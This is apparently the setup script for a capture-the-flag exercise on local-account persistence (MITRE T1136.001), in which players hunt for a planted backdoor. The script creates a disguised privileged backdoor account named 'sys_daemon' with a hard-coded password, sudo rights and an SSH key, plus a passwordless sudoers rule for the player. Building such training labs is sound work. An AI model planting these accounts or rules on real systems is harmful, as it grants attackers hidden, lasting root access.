#!/bin/bash
# T1136.001 – Create Local Account Persistence | Challenge Setup
# Ubuntu 22.04/24.04
set -euo pipefail
PLAYER="player"; PASS="Player@123"
FLAG="HACKTIFY{HIDDEN_ACCOUNT_PERSISTENCE_$(hostname|sha256sum|cut -c1-8)}"
id "${PLAYER}" &>/dev/null || { useradd -m -s /bin/bash "${PLAYER}"; echo "${PLAYER}:${PASS}" | chpasswd; }
echo "${PLAYER} ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/player-acct
chmod 440 /etc/sudoers.d/player-acct

# Create hidden backdoor account (looks like a system account)
BACKDOOR_USER="sys_daemon"
BACKDOOR_PASS="B@ckd00r_Persist!"
useradd -m -s /bin/bash -u 999 -g 0 -c "System Daemon" "${BACKDOOR_USER}" 2>/dev/null || true
echo "${BACKDOOR_USER}:${BACKDOOR_PASS}" | chpasswd
# Add to sudo group (simulating privilege persistence)
usermod -aG sudo "${BACKDOOR_USER}" 2>/dev/null || true

# Also set up SSH key for the backdoor account
mkdir -p /home/${BACKDOOR_USER}/.ssh && chmod 700 /home/${BACKDOOR_USER}/.ssh
ssh-keygen -t ed25519 -f /home/${BACKDOOR_USER}/.ssh/backdoor_key -N "" -q
cat /home/${BACKDOOR_USER}/.ssh/backdoor_key.pub > /home/${BACKDOOR_USER}/.ssh/authorized_keys
chmod 600 /home/${BACKDOOR_USER}/.ssh/authorized_keys
chown -R ${BACKDOOR_USER}:${BACKDOOR_USER} /home/${BACKDOOR_USER}/.ssh

mkdir -p /root/.flags && chmod 700 /root/.flags
echo "${FLAG}" > /root/.flags/flag.txt && chmod 600 /root/.flags/flag.txt

cat > /home/${PLAYER}/README.txt << 'EOF'
=== T1136.001 Create Local Account Persistence Challenge ===
Login  : player / Player@123
Goal   : 1. Find the hidden backdoor account created by an attacker
         2. Identify what privileges it has
         3. Switch to it and read /root/.flags/flag.txt
Hints  : Check /etc/passwd for suspicious accounts (look at UIDs, GIDs, shells)
         Who is in the sudo group? Who has a home directory + shell?
         Check /home for unexpected directories.
EOF
chown ${PLAYER}:${PLAYER} /home/${PLAYER}/README.txt
echo "[+] T1136.001 Hidden account persistence setup complete."
